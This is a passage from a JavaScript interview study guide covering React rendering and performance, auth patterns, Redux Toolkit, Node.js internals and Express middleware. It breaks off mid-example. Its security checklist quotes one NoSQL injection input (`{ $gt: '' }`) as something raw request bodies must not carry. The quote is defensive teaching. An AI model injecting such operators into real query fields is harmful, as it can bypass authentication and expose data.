#### Fragments

`<>...</>` or `<Fragment key={id}>`: group elements without adding a DOM node.

#### Reuse patterns

| Pattern | Idea | Today |
|---|---|---|
| **Composition** (`children`) | pass components into components | ✅ first choice |
| **HOC** | `withAuth(Component)` returns a wrapped component | older code |
| **Render props** | `<Mouse render={(pos) => ...} />` | older code |
| **Custom hooks** | share logic, not UI | ✅ the modern way |

#### Synthetic events

React wraps native events in a `SyntheticEvent` with the same API in every browser. Listeners are attached at the **root** (event delegation!).

### Modern React (18 & 19) 🆕

| Feature | What it does |
|---|---|
| Automatic batching | multiple `setState`s anywhere → one render |
| `useTransition` | mark an update as **non-urgent** so typing stays smooth |
| `useDeferredValue` | show a slightly old value while the new one renders |
| `useId` | stable unique ids (for accessibility attributes) |
| **Server Components** | components that run **only on the server**: no state/effects, zero JS sent to the client |
| `'use client'` | marks a component that needs interactivity (state, effects, handlers) |
| Actions / `useActionState` / `useOptimistic` (19) | simpler form submissions and optimistic UI |
| `use()` (19) | read a promise or context during render |
| `ref` as a prop (19) | no more `forwardRef` |

#### Rendering strategies (Next.js)

| | Where HTML is built | When | Good for |
|---|---|---|---|
| **CSR** | browser | at runtime | dashboards behind a login |
| **SSR** | server | on **every request** | personalized, SEO-critical pages |
| **SSG** | server | at **build** time | blogs, docs, marketing |
| **ISR** | server | build time + re-generated every N seconds | product pages |

**Hydration** = React attaching event handlers to the server-rendered HTML so it becomes interactive.

### ✅ Key takeaways

- React re-runs components when state, the parent, or context changes, then updates **only the DOM differences**.
- `setState` is **async + batched**. Use `setX(prev => ...)` when the new value depends on the old one.
- **Never mutate** state: create new arrays and objects.
- Use **stable keys** (ids), not indexes, for dynamic lists.
- `useEffect` = side effects + cleanup. Watch the dependency array and **stale closures**.
- `useRef` = persists without re-rendering.
- `memo` / `useMemo` / `useCallback` are about **reference equality**. Use them when measured.
- Hooks rely on **call order**: no hooks in conditions or loops.

### 🗣️ How to answer "What is the virtual DOM?"

> "It's a lightweight JS representation of the UI. When state changes, React re-renders components into a new virtual DOM tree, diffs it against the previous one (reconciliation), and applies only the minimal changes to the real DOM. Keys help it match list items efficiently."

[⬆ Back to contents](#-contents)

---

## 17. React: Advanced & Performance

> **In one line:** at 5 years, interviewers expect you to know **how** React renders, **why** it re-renders, and **how to keep a big app fast**.

🧪 **Practice:** `16-react-advanced/`  ·  📌 **Why here:** Builds directly on the React chapter: rendering internals, performance, auth, Redux Toolkit.

### What happens when a component re-renders? 🔁

A re-render is **React calling your component function again**. It is not the same as updating the DOM.

```
1. Trigger   → setState / parent re-rendered / context changed
2. Render    → React calls your function, gets new JSX (a new virtual DOM tree)
3. Diff      → compares the new tree with the old one (reconciliation)
4. Commit    → applies ONLY the differences to the real DOM
5. Effects   → useLayoutEffect (before paint) → browser paints → useEffect (after paint)
```

> 💡 **Key line for interviews:** "Render is cheap-ish, commit is expensive. A re-render does not mean the DOM changed. React only touches the DOM nodes that actually differ."

During a re-render:
- All local variables and functions are **created again**.
- State and refs **keep their values** (React stores them outside your function).
- **All children re-render too** by default, even if their props didn't change.

### Reconciliation & Fiber 🧬

#### Reconciliation: the diffing rules

Comparing two trees perfectly is O(n³). React uses two shortcuts to make it **O(n)**:

| Rule | Meaning |
|---|---|
| Different element type → rebuild | `<div>` became `<span>`, or `<A>` became `<B>` → old subtree destroyed (state lost), new one created |
| Same type → update | keep the DOM node, update only the changed attributes |
| Lists use `key` | keys tell React which item is which, so it can move items instead of recreating them |

```jsx
// ❌ state of <Counter> is lost every toggle: the parent type changes
{isAdmin ? <div><Counter /></div> : <section><Counter /></section>}
```

#### Fiber: the engine behind it (React 16+)

**Fiber** is React's reconciliation engine. Each component is a **fiber**: a small object holding its type, props, state and links to parent/child/sibling.

| Old stack reconciler | Fiber |
|---|---|
| Recursive, **cannot stop** once started | Work split into **units**, can **pause, resume, abort** |
| Big update → frozen UI | Urgent work (typing) can interrupt less urgent work |
| No priorities | **Priorities / lanes** |

Fiber works in two phases:

| Phase | Can be interrupted? | What it does |
|---|---|---|
| **Render phase** | ✅ yes | calls components, builds the work-in-progress tree, diffs |
| **Commit phase** | ❌ no | applies DOM changes, runs effects, all at once |

> 🗣️ **Interview answer:** "Fiber is React's reconciler since React 16. It breaks rendering into small units of work so React can pause and prioritise, for example keeping typing smooth while a large list renders. It's what makes concurrent features like `useTransition` possible."

### `useEffect` vs `useLayoutEffect` ⏱️

| | `useEffect` | `useLayoutEffect` |
|---|---|---|
| Runs | **after** the browser paints | **after DOM update, before paint** |
| Blocks painting? | ❌ no | ✅ yes (synchronous) |
| Use for | data fetching, subscriptions, logging, timers | **measuring the DOM** (size/position) and fixing layout before the user sees it |
| Default choice | ✅ always start here | only when you see a flicker |

```jsx
function Tooltip({ targetRect }) {
  const ref = useRef();
  const [top, setTop] = useState(0);

  useLayoutEffect(() => {
    const height = ref.current.getBoundingClientRect().height;
    setTop(targetRect.top - height); // fixed before paint → no flicker
  }, [targetRect]);

  return <div ref={ref} style={{ top }}>Hi</div>;
}
```

> ⚠️ With `useEffect` here, the user would see the tooltip in the wrong place for one frame, then jump.

### What causes unnecessary re-renders? 🐌

| Cause | Example | Fix |
|---|---|---|
| Parent re-renders | any state change in the parent | `React.memo` on the child, or move state down |
| New object/array prop every render | `<Chart options={{ color: 'red' }} />` | `useMemo`, or define it outside the component |
| New function prop every render | `<Row onClick={() => select(id)} />` | `useCallback` (+ `memo` on the child) |
| Context value changes | `value={{ user, setUser }}` creates a new object every render | `useMemo` the value; split contexts |
| State too high up | form input state in `App` → whole app re-renders on each keystroke | **move state down** to where it's used |
| Index as key in a changing list | items re-mount, state gets mixed up | stable ids as keys |
| Storing derived data in state | `fullName` stored + synced in an effect | compute it during render |

#### Move state down / lift content up (no memo needed)

```jsx
// ❌ typing re-renders <ExpensiveTree />
function App() {
  const [text, setText] = useState('');
  return <><input value={text} onChange={e => setText(e.target.value)} /><ExpensiveTree /></>;
}

// ✅ state lives in its own component
function SearchBox() {
  const [text, setText] = useState('');
  return <input value={text} onChange={e => setText(e.target.value)} />;
}
function App() {
  return <><SearchBox /><ExpensiveTree /></>;
}
```

> 🔍 **How to find them:** React DevTools → Profiler → "Highlight updates when components render" and "Why did this render?".

### `React.memo`, `useMemo`, `useCallback` (quick recap)

| Tool | Memoizes | Use when |
|---|---|---|
| `React.memo(Comp)` | a **component** (skips render if props are shallow-equal) | child is expensive and re-renders with the same props |
| `useMemo(() => value, deps)` | a **value** | expensive calculation, or keeping an object reference stable |
| `useCallback(fn, deps)` | a **function** reference | passing a callback to a `memo` child or an effect dependency |

```js
useCallback(fn, deps)  ===  useMemo(() => fn, deps)
```

> ⚠️ `useCallback` alone does nothing useful. It only helps if the receiver **cares** about the reference (a `memo` child or a dependency array).
>
> 💡 **React 19 + React Compiler** can add this memoization automatically. You'll still be asked about it in interviews.

### Optimising a large React application 🚀

Answer in **layers**. That shows seniority.

| Layer | Techniques |
|---|---|
| **Bundle (load time)** | code splitting per route (`lazy` + `Suspense`), tree shaking, analyse the bundle (`vite-bundle-visualizer` / `webpack-bundle-analyzer`), replace heavy libraries (moment → dayjs), dynamic `import()` for rarely-used features |
| **Rendering** | avoid unnecessary re-renders (section 4), `memo`/`useMemo`/`useCallback` where measured, stable keys |
| **Big lists** | **virtualization** (section 7), pagination, infinite scroll |
| **State** | keep state local, split contexts, use selectors (Redux `useSelector` picks small slices) |
| **Data** | cache server data (**TanStack Query / RTK Query**), dedupe requests, prefetch, debounce search |
| **Responsiveness** | `useTransition` / `useDeferredValue` for heavy updates, web workers for CPU work |
| **Assets** | lazy-load images (`loading="lazy"`), WebP/AVIF, CDN, compress (gzip/brotli) |
| **Measure** | React Profiler, Lighthouse, Core Web Vitals (LCP, INP, CLS) |

> 🗣️ **Interview answer:** "First I measure with the Profiler and Lighthouse instead of guessing. Then I work in layers: smaller bundles with route-level code splitting, fewer re-renders by keeping state local and memoizing where it's proven, virtualization for long lists, and a data-caching layer like React Query so we don't refetch the same data."

### A table with 50,000 records 📊

Rendering 50,000 rows = 50,000+ DOM nodes → slow first render, laggy scroll, high memory.

#### Options (combine them)

| Option | Idea |
|---|---|
| **Server-side pagination** ⭐ | the API returns 50 rows per page (`?page=2&limit=50`). Best when users don't need everything at once |
| **Virtualization** ⭐ | render only the ~30 rows that are **visible**, plus a small buffer |
| **Infinite scroll** | load more rows as the user scrolls (often + virtualization) |
| **Server-side filter/sort/search** | don't ship 50k rows to sort them in the browser |
| **Memoized rows** | `React.memo(Row)` so one row changing doesn't re-render all of them |
| **Debounced filtering** | `useDeferredValue` or debounce the search input |
| **Web worker** | heavy sorting/aggregation off the main thread |

#### How virtualization works

```
  total height = 50,000 × 40px (a tall empty spacer keeps the scrollbar right)
 ┌──────────────────────┐
 │ (not rendered)        │
 ├──────────────────────┤ ← scrollTop
 │ row 1200  rendered    │
 │ row 1201  rendered    │   only ~30 real DOM rows,
 │ ...                   │   absolutely positioned
 │ row 1230  rendered    │
 ├──────────────────────┤
 │ (not rendered)        │
 └──────────────────────┘
```

```jsx
import { FixedSizeList } from 'react-window';

<FixedSizeList height={600} itemCount={rows.length} itemSize={40} width="100%">
  {({ index, style }) => <div style={style}>{rows[index].name}</div>}
</FixedSizeList>
```

Libraries: `react-window`, `react-virtuoso`, `@tanstack/react-virtual`, AG Grid / MUI DataGrid (built in).

> 🗣️ **Interview answer:** "I wouldn't render 50,000 rows. I'd paginate, filter and sort on the server, and if the user needs to scroll a long list, I'd virtualize it with react-window so only the visible rows exist in the DOM. Rows are memoized, and search input is debounced."

### Authentication in React 🔐

#### Where to keep the token

| Storage | XSS risk | CSRF risk | Verdict |
|---|---|---|---|
| `localStorage` | ❌ any injected script can read it | ✅ safe | simple but riskier |
| **`HttpOnly` cookie** | ✅ JS can't read it | ⚠️ needs `SameSite` / CSRF token | ⭐ recommended |
| Memory (a variable/state) | ✅ safe-ish | ✅ safe | lost on refresh → pair with a refresh cookie |

**Common production setup:** access token in **memory** (short-lived, ~15 min) + refresh token in an **HttpOnly, Secure, SameSite** cookie. On page load, call `/refresh` to get a new access token.

#### Auth context + protected route

```jsx
const AuthContext = createContext(null);

export function AuthProvider({ children }) {
  const [user, setUser] = useState(null);
  const [loading, setLoading] = useState(true);

  useEffect(() => {
    api.get('/me').then(r => setUser(r.data)).catch(() => setUser(null)).finally(() => setLoading(false));
  }, []);

  const value = useMemo(() => ({ user, setUser, loading }), [user, loading]);
  return <AuthContext.Provider value={value}>{children}</AuthContext.Provider>;
}

export const useAuth = () => useContext(AuthContext);
```

```jsx
// React Router v6
function ProtectedRoute({ roles }) {
  const { user, loading } = useAuth();
  const location = useLocation();

  if (loading) return <Spinner />;
  if (!user) return <Navigate to="/login" state={{ from: location }} replace />;
  if (roles && !roles.includes(user.role)) return <Navigate to="/403" replace />;
  return <Outlet />;
}

<Route element={<ProtectedRoute roles={['admin']} />}>
  <Route path="/admin" element={<AdminPage />} />
</Route>
```

#### Refresh tokens automatically (axios interceptor)

```js
api.interceptors.response.use(
  res => res,
  async err => {
    const original = err.config;
    if (err.response?.status === 401 && !original._retry) {
      original._retry = true;
      await api.post('/auth/refresh');   // cookie is sent automatically
      return api(original);              // retry the failed request
    }
    return Promise.reject(err);
  }
);
```

> ⚠️ **Frontend checks are for UX only.** Anyone can edit JS in the browser. The **server must check permissions on every request.**

### Redux Toolkit, middleware & async thunks 🗃️

#### Why Redux Toolkit (RTK)?

Plain Redux needed a lot of boilerplate (action types, action creators, switch statements, manual copying). RTK is the **official, recommended** way to write Redux.

```js
import { createSlice, createAsyncThunk, configureStore } from '@reduxjs/toolkit';

export const fetchUsers = createAsyncThunk('users/fetch', async (_, { rejectWithValue }) => {
  try {
    const res = await fetch('/api/users');
    return await res.json();          // becomes action.payload
  } catch (e) {
    return rejectWithValue(e.message);
  }
});

const usersSlice = createSlice({
  name: 'users',
  initialState: { list: [], status: 'idle', error: null },
  reducers: {
    userAdded(state, action) {
      state.list.push(action.payload); // looks like mutation; Immer makes it immutable
    },
  },
  extraReducers: builder => {
    builder
      .addCase(fetchUsers.pending,   state => { state.status = 'loading'; })
      .addCase(fetchUsers.fulfilled, (state, action) => { state.status = 'done'; state.list = action.payload; })
      .addCase(fetchUsers.rejected,  (state, action) => { state.status = 'failed'; state.error = action.payload; });
  },
});

export const store = configureStore({ reducer: { users: usersSlice.reducer } });
```

```jsx
const users = useSelector(state => state.users.list); // re-renders only if this slice changes
const dispatch = useDispatch();
useEffect(() => { dispatch(fetchUsers()); }, [dispatch]);
```

#### Middleware

Middleware sits **between dispatching an action and the reducer**:

```
dispatch(action) → middleware 1 → middleware 2 → reducer → new state
```

```js
const logger = store => next => action => {
  console.log('dispatching', action.type);
  const result = next(action);           // pass it on
  console.log('next state', store.getState());
  return result;
};
```

| Middleware | Purpose |
|---|---|
| **redux-thunk** (built into RTK) | lets you dispatch **functions** for async logic |
| redux-saga | complex async flows using generators |
| RTK Query | data fetching + caching built into RTK |

#### Context API vs Redux Toolkit

| | Context API | Redux Toolkit |
|---|---|---|
| Purpose | **passing** values down (dependency injection) | **managing** complex global state |
| Re-renders | every consumer re-renders when the value changes | `useSelector` re-renders only when the selected slice changes |
| DevTools | ❌ | ✅ time-travel debugging |
| Async | do it yourself | thunks / RTK Query |
| Good for | theme, locale, logged-in user | large apps, frequent updates, many features sharing state |

> 💡 **Server state** (data from APIs) is often better in **React Query / RTK Query** than in Redux or Context.

### SSR, hydration & concurrent rendering 🌊

#### CSR vs SSR vs SSG

| | Where HTML is built | First load | SEO | Example |
|---|---|---|---|---|
| **CSR** | browser (JS builds the page) | slower (blank until JS loads) | weaker | Vite React app |
| **SSR** | server, **per request** | fast first paint | ✅ | Next.js `getServerSideProps` / server components |
| **SSG** | at **build time** | fastest | ✅ | blogs, docs |
| **ISR** | SSG + re-generate in the background | fast | ✅ | Next.js `revalidate` |

#### Hydration

SSR sends ready-made HTML, but it isn't interactive yet. **Hydration** = React runs in the browser, rebuilds the virtual DOM and **attaches event handlers** to the existing HTML.

```js
hydrateRoot(document.getElementById('root'), <App />);
```

> ⚠️ **Hydration mismatch:** the server HTML differs from the first client render. Common causes: `Date.now()`, `Math.random()`, `window`/`localStorage` used during render. Fix: move browser-only code into `useEffect`.

#### Concurrent rendering (React 18+)

| Feature | What it does |
|---|---|
| **Automatic batching** | many `setState` calls → one render, even inside promises/timeouts |
| `useTransition` | marks an update as **non-urgent**; typing stays smooth while a big list updates |
| `useDeferredValue` | gives you a "lagging" copy of a value for expensive rendering |
| Suspense for data / streaming SSR | send HTML in chunks; show fallbacks while parts load |

```jsx
const [isPending, startTransition] = useTransition();
function onChange(e) {
  setText(e.target.value);                         // urgent
  startTransition(() => setFiltered(filter(e.target.value))); // can wait
}
```

### Portals, forwardRef, lazy loading (quick reference)

```jsx
// Portal: render outside the parent DOM node (modals, tooltips); events still bubble through React tree
createPortal(<Modal />, document.getElementById('modal-root'));

// forwardRef: let a parent get a ref to a DOM node inside your component
const Input = forwardRef((props, ref) => <input ref={ref} {...props} />);
// React 19: `ref` is a normal prop, forwardRef is no longer needed

// Lazy loading a route
const Admin = lazy(() => import('./Admin'));
<Suspense fallback={<Spinner />}><Admin /></Suspense>
```

| Concept | One-liner |
|---|---|
| Error boundary | class component with `getDerivedStateFromError` / `componentDidCatch`; catches **render** errors, **not** event handlers or async code |
| Fragment | `<>...</>` groups children without an extra DOM node |
| Lifecycle (class) | mount: `constructor → render → componentDidMount`; update: `render → componentDidUpdate`; unmount: `componentWillUnmount` |

### ✅ Key takeaways

- Re-render = function runs again; **commit** = DOM actually changes.
- Fiber splits rendering into interruptible units → enables concurrent features.
- `useLayoutEffect` only for measuring the DOM before paint; otherwise `useEffect`.
- Fix re-renders by **moving state down** first, memoizing second.
- 50k rows → **paginate on the server + virtualize** on the client.
- Tokens → HttpOnly cookies; protected routes are UX, the **server** enforces access.
- Context passes values; Redux Toolkit manages complex, frequently-changing state.

[⬆ Back to contents](#-contents)

---

# Part 8: Node.js & APIs

## 18. Node.js & Express

> **In one line:** Node runs JavaScript **outside the browser**, handling thousands of connections on one thread by never waiting on I/O.

🧪 **Practice:** `14-node-express/`  ·  📌 **Why here:** Builds on the event loop, modules and EventEmitter from earlier chapters.

### What is Node? 🟢

```
Node.js = V8 (runs JS) + libuv (event loop, async I/O, thread pool) + built-in modules (fs, http, ...)
```

- **Single-threaded** for your JS code.
- **Non-blocking I/O:** while waiting for a file or database, it serves other requests.
- **Event-driven:** work finishes → callback queued → event loop runs it.

| ✅ Great for | ❌ Not great for |
|---|---|
| APIs, real-time apps (chat), streaming, microservices | heavy CPU work (video encoding, big calculations) on the main thread |

#### Browser JS vs Node

| | Browser | Node |
|---|---|---|
| Global object | `window` | `global` (both have `globalThis`) |
| DOM | ✅ | ❌ |
| File system, OS access | ❌ | ✅ |
| Modules | ESM | CommonJS + ESM |

### How Node does async: the thread pool 🧵

"Single-threaded" means **your JS** runs on one thread. Underneath, libuv helps:

```
          ┌───────────────────────────┐
 Your JS ─▶│  Main thread (event loop) │
          └──────────┬────────────────┘
                     │ hands off slow work
        ┌────────────┴────────────┐
        ▼                         ▼
  OS async I/O               libuv thread pool (default 4 threads)
  (network sockets)          fs, dns.lookup, crypto (pbkdf2, scrypt), zlib
```

When the work is done, the callback goes into a queue and the event loop runs it on the main thread.

> 💡 Thread pool size: `UV_THREADPOOL_SIZE` (default **4**).

### Node's event loop phases 🔄

Node's loop has **phases**. Each phase has its own queue:

```
   ┌──▶ 1. timers          setTimeout / setInterval callbacks
   │    2. pending         some system I/O callbacks
   │    3. poll            new I/O events (most callbacks: fs, network)
   │    4. check           setImmediate callbacks
   └─── 5. close           'close' events (socket.on('close'))
```

**Between every callback:** Node empties the `process.nextTick` queue first, then the promise microtask queue.

```
priority:  process.nextTick  >  Promise microtasks  >  phase callbacks
```

#### Example

```js
setTimeout(() => console.log('timeout'), 0);
setImmediate(() => console.log('immediate'));
Promise.resolve().then(() => console.log('promise'));
process.nextTick(() => console.log('nextTick'));
console.log('sync');
```

```
sync
nextTick
promise
timeout     ← (timeout vs immediate order can vary in the main script)
immediate
```

**Inside an I/O callback**, `setImmediate` **always** runs before `setTimeout(0)`: the check phase comes right after poll.

> ⚠️ A recursive `process.nextTick` can **starve** the event loop: I/O never gets a turn.

### Blocking vs non-blocking 🚦

```js
const fs = require('node:fs');

// ❌ Blocking: the whole server waits; every other user is stuck
const data = fs.readFileSync('big.txt', 'utf8');

// ✅ Callback (error-first)
fs.readFile('big.txt', 'utf8', (err, data) => {
  if (err) return console.error(err);
  console.log(data);
});

// ✅ Promise / async-await (modern)
const fsp = require('node:fs/promises');
const text = await fsp.readFile('big.txt', 'utf8');
```

> ✅ `*Sync` functions are fine at **startup** (reading config), never inside request handlers.

#### Error-first callbacks

The Node convention: the callback's **first argument is the error** (or `null`).

```js
fs.readFile('x.txt', (err, data) => { ... });
```

`util.promisify(fn)` turns such functions into promise-returning ones.

### Modules in Node 📦

#### The module wrapper (classic question)

Node wraps every CommonJS file in a function:

```js
(function (exports, require, module, __filename, __dirname) {
  // your file's code
});
```

That's why these 5 "globals" exist in every file, and why top-level variables stay **private** to the file.

#### `module.exports` vs `exports`

`exports` starts as a **shortcut** to `module.exports`. What gets exported is always `module.exports`.

```js
exports.a = 1;              // ✅ adds to module.exports
module.exports = { b: 2 };  // ✅ replaces the export
exports = { c: 3 };         // ❌ just re-points the local variable: exports nothing
```

#### `require` caches

A module's code runs **once**, on the first `require`. Later requires get the **same object**, which makes modules natural singletons (DB connections, config).

#### ESM in Node

Use `.mjs` files or `"type": "module"` in `package.json`. No `__dirname`: use `import.meta.dirname` (Node 20.11+).

### Buffers & streams 🌊

#### Buffer

Raw **binary** data (bytes): file contents, images, network packets.

```js
const buf = Buffer.from('hi');
buf;            // <Buffer 68 69>
buf.toString(); // 'hi'
```

#### Why streams?

```js
// ❌ loads a 2 GB file into memory at once
const data = await fsp.readFile('movie.mp4');

// ✅ processes it in small chunks (~64 KB)
fs.createReadStream('movie.mp4').pipe(res);
```

| Stream type | Example |
|---|---|
| **Readable** | `fs.createReadStream`, an HTTP request (`req`) |
| **Writable** | `fs.createWriteStream`, an HTTP response (`res`) |
| **Duplex** | a TCP socket (both read and write) |
| **Transform** | `zlib.createGzip()` (changes the data as it passes) |

```js
const { pipeline } = require('node:stream/promises');
await pipeline(
  fs.createReadStream('log.txt'),
  zlib.createGzip(),
  fs.createWriteStream('log.txt.gz'),
); // pipeline handles errors and cleanup ✅
```

**Backpressure:** when the writer is slower than the reader, the stream **pauses** reading so memory doesn't explode. `pipe` and `pipeline` handle it for you.

### Error handling 🧯

| Kind | Example | What to do |
|---|---|---|
| **Operational** (expected) | file not found, DB down, bad input | handle it: retry, 4xx/5xx response |
| **Programmer** (bugs) | `undefined.x`, wrong argument types | fix the code; crash and restart |

```js
// Last-resort safety nets: log, then exit (the process is in an unknown state)
process.on('uncaughtException', (err) => {
  logger.fatal(err);
  process.exit(1);
});
process.on('unhandledRejection', (reason) => {
  logger.fatal(reason);
  process.exit(1);
});
```

> 💡 Since Node 15, an unhandled promise rejection **crashes the process** by default.

### `process` & environment 🌍

```js
process.env.PORT        // environment variables (secrets, config)
process.argv            // command-line arguments
process.exit(1)         // exit (0 = success, anything else = failure)
process.cwd()           // current working directory
process.memoryUsage()
```

Store secrets in **environment variables**, never in code. Locally: a `.env` file loaded with `node --env-file=.env` or the `dotenv` package. Never commit `.env`.

### Scaling Node 📈

One Node process = one CPU core for JS. To use more:

| Tool | What it does | Use for |
|---|---|---|
| **cluster** | runs several copies of your server sharing one port | use all CPU cores for an HTTP server |
| **worker_threads** | real threads inside one process, can share memory | heavy CPU tasks (image processing, parsing) |
| **child_process** | runs a separate program | shell commands, other scripts |
| **PM2** | process manager: cluster mode, auto-restart, logs | production |

`child_process` methods:

| Method | Output | Use for |
|---|---|---|
| `spawn` | streamed | long-running processes, big output |
| `exec` | buffered, runs in a shell | short commands (`ls`, `git status`) |
| `fork` | a Node script with an IPC message channel | parent ↔ child Node messages |

Beyond one machine: run multiple servers behind a **load balancer** and keep them **stateless** (sessions in Redis / JWT).

### Express basics 🚂

```js
const express = require('express');
const app = express();

app.use(express.json()); // parse JSON bodies → req.body

app.get('/users/:id', async (req, res) => {
  req.params.id;   // from the path:  /users/42 → '42'
  req.query.sort;  // from the query string: ?sort=name → 'name'
  req.body;        // from the body (needs express.json())
  res.status(200).json({ id: req.params.id });
});

app.listen(3000);
```

#### Middleware: the heart of Express 🧅

A **middleware** is a function `(req, res, next)` that runs **in order** for each request.

```
Request ─▶ logger ─▶ express.json ─▶ auth ─▶ route handler ─▶ Response
              next()        next()      next()
```

```js
function logger(req, res, next) {
  console.log(req.method, req.url);
  next(); // ⚠️ forget this → the request hangs forever
}

function auth(req, res, next) {
  if (!req.headers.authorization) {
    return res.status(401).json({ error: 'Unauthorized' }); // ends the chain
  }
  next();
}

app.use(logger);                 // every request
app.get('/profile', auth, handler); // only this route
```

Each middleware must **either** call `next()` **or** send a response.

#### Error-handling middleware

It's recognised by having **4 parameters**. Put it **last**.

```js
app.use((err, req, res, next) => {
  console.error(err);
  res.status(err.status || 500).json({ error: err.message });
});

// send errors to it:
next(new Error('Something broke'));
```

> 💡 **Express 5** automatically forwards errors from `async` handlers (rejected promises) to the error middleware. In Express 4 you had to `try/catch` and call `next(err)` yourself.

#### Routers: organize routes

```js
// routes/users.js
const router = express.Router();
router.get('/', listUsers);
router.post('/', createUser);
module.exports = router;

// app.js
app.use('/api/users', require('./routes/users'));
```

### REST API essentials 🌐

| Method | Action | Example | Idempotent? |
|---|---|---|---|
| `GET` | read | `GET /users/1` | ✅ |
| `POST` | create | `POST /users` | ❌ |
| `PUT` | replace the whole thing | `PUT /users/1` | ✅ |
| `PATCH` | update some fields | `PATCH /users/1` | usually ❌ (depends) |
| `DELETE` | delete | `DELETE /users/1` | ✅ |

**Idempotent** = doing it twice has the same effect as doing it once.

#### Status codes to know

| Code | Meaning |
|---|---|
| `200` OK | success |
| `201` Created | after a successful POST |
| `204` No Content | success with no body (often DELETE) |
| `301` / `302` | redirect (permanent / temporary) |
| `304` Not Modified | use your cached copy |
| `400` Bad Request | invalid input |
| `401` Unauthorized | **not logged in** (who are you?) |
| `403` Forbidden | logged in but **not allowed** |
| `404` Not Found | doesn't exist |
| `409` Conflict | e.g. email already registered |
| `422` Unprocessable | validation failed |
| `429` Too Many Requests | rate-limited |
| `500` Internal Server Error | the server broke |
| `503` Service Unavailable | down / overloaded |

### Authentication 🔐

#### Passwords: hash, never store them

```js
const bcrypt = require('bcrypt');
const hash = await bcrypt.hash(password, 12);     // on sign-up: store the hash
const ok = await bcrypt.compare(password, hash);  // on login
```

Hashing is **one-way**. bcrypt adds a **salt** (so identical passwords get different hashes) and is deliberately **slow** (to resist brute force).

#### Sessions vs JWT

| | Session | JWT |
|---|---|---|
| Stored where | server (memory / Redis); the browser has a session-id cookie | client holds the token |
| Server state | stateful | **stateless** |
| Logout / revoke | easy: delete the session | hard: it's valid until it expires (use short expiry + refresh tokens) |
| Scaling | needs a shared session store | easy |

#### JWT structure

```
xxxxx.yyyyy.zzzzz
header.payload.signature
```

- The **payload is only base64-encoded, NOT encrypted**: anyone can read it. Never put passwords in it.
- The **signature** proves it wasn't changed (made with a server secret).
- Common setup: a short-lived **access token** (~15 min) + a long-lived **refresh token** in an `HttpOnly` cookie.

```js
const jwt = require('jsonwebtoken');
const token = jwt.sign({ userId: 1, role: 'admin' }, process.env.JWT_SECRET, { expiresIn: '15m' });
const payload = jwt.verify(token, process.env.JWT_SECRET); // throws if invalid/expired
```

**Authentication** = who you are. **Authorization** = what you're allowed to do.

### Security checklist 🛡️

| Risk | Protection |
|---|---|
| Insecure HTTP headers | `helmet` |
| Cross-origin calls | `cors` with an explicit origin list |
| Brute force / DoS | rate limiting (`express-rate-limit`) |
| Bad input | validate everything (`zod`, `joi`, `express-validator`) |
| SQL / NoSQL injection | parameterized queries; never put raw `req.body` into a DB query (e.g. `{ $gt: '' }` in Mongo) |
| Leaked secrets | env variables, never commit `.env` |
| Weak passwords | bcrypt / argon2 |
| Vulnerable packages | `npm audit`, keep dependencies updated |
| Leaking error details | generic messages in production |

### npm essentials 📦

| Thing | Meaning |
|---|---|
| `dependencies` | needed at runtime (`express`) |
| `devDependencies` | only for development (`jest`, `eslint`, `nodemon`) |
| `package-lock.json` | exact installed versions: commit it ✅ |
| `npm install` | install, may update the lock file |
| `npm ci` | clean install **exactly** from the lock file (CI/production) |
| `npx tool` | run a package without installing it globally |

#### Semantic versioning: `MAJOR.MINOR.PATCH`

```
4.18.2
│  │  └─ patch: bug fixes
│  └──── minor: new features, backwards compatible
└─────── major: breaking changes
```

| Range | Allows |
|---|---|
| `^4.18.2` | `4.x.x` (minor + patch updates), the npm default |
| `~4.18.2` | `4.18.x` (patch updates only) |
| `4.18.2` | exactly this version |

### ✅ Key takeaways

- Node = V8 + libuv. Your JS is single-threaded; I/O runs in the background (OS or thread pool).
- Event loop phases: **timers → poll → check (setImmediate) → close**, with `nextTick` and promises between callbacks.
- Never use `*Sync` or heavy CPU work in request handlers.
- `module.exports` is what's exported; re-assigning `exports` breaks it.
- Streams process data in chunks; `pipeline` handles backpressure and errors.
- Express = a chain of middleware. Call `next()` or send a response. Error middleware has 4 args.
- Hash passwords with bcrypt. JWT payloads are **readable**. 401 = who are you, 403 = not allowed.

### 🗣️ How to answer "How does Node handle many requests on one thread?"

> "Node runs JS on a single thread but never waits for I/O. Slow operations like network and file access are handed to the OS or libuv's thread pool, and the event loop keeps serving other requests. When an operation finishes, its callback is queued and run on the main thread. That's why Node is excellent for I/O-heavy apps but CPU-heavy work should go to worker threads."

[⬆ Back to contents](#-contents)

---

## 19. Express & REST API Design

> **In one line:** a good API is **predictable**: clear URLs, correct methods and status codes, validated input, one error format, and safe retries.

🧪 **Practice:** `18-express-api/`  ·  📌 **Why here:** Deepens the Express basics: middleware order, error handling, REST, pagination, idempotency, webhooks.

### Express architecture 🚂

Express is a thin layer over Node's `http` module. Everything is **middleware**: a function that receives the request, and either responds or passes control on.

```
Request ─▶ [ helmet ] ─▶ [ cors ] ─▶ [ json parser ] ─▶ [ auth ] ─▶ [ route handler ] ─▶ Response
                                                                          │ throws
                                                                          ▼
                                                                   [ error handler ]
```

```js
const express = require('express');
const app = express();

app.use(helmet());
app.use(cors({ origin: ['https://myapp.com'], credentials: true }));
app.use(express.json({ limit: '1mb' }));
app.use(requestLogger);

app.use('/api/v1/users', usersRouter);

app.use(notFound);       // 404 for unknown routes
app.use(errorHandler);   // ALWAYS last

app.listen(3000);
```

### Middleware & execution order 🔗

```js
function middleware(req, res, next) {
  // 1. do something with req/res
  // 2. either respond:   res.json(...)
  //    or pass on:       next()
  //    or report error:  next(err)
}
```

| Rule | Detail |
|---|---|
| Runs in the **order you register it** | `app.use(a); app.use(b);` → a then b |
| Must call `next()` or respond | otherwise the request **hangs** |
| `next(err)` | skips normal middleware, jumps to the **error handler** |
| Error handler has **4 params** | `(err, req, res, next)`: Express detects it by the argument count |
| Route-level middleware | `router.get('/admin', auth, isAdmin, handler)` |

#### Order puzzle (asked in interviews)

```js
app.use((req, res, next) => { console.log('A'); next(); console.log('A after'); });
app.use((req, res, next) => { console.log('B'); next(); });
app.get('/', (req, res) => { console.log('C'); res.send('ok'); });
```

Output: `A`, `B`, `C`, `A after`. `next()` calls the next middleware **like a normal function**, and the code after it runs when that returns.

#### Custom middleware examples

```js
// Timing logger
function requestLogger(req, res, next) {
  const start = Date.now();
  res.on('finish', () => console.log(`${req.method} ${req.originalUrl} ${res.statusCode} ${Date.now() - start}ms`));
  next();
}

// Auth
function auth(req, res, next) {
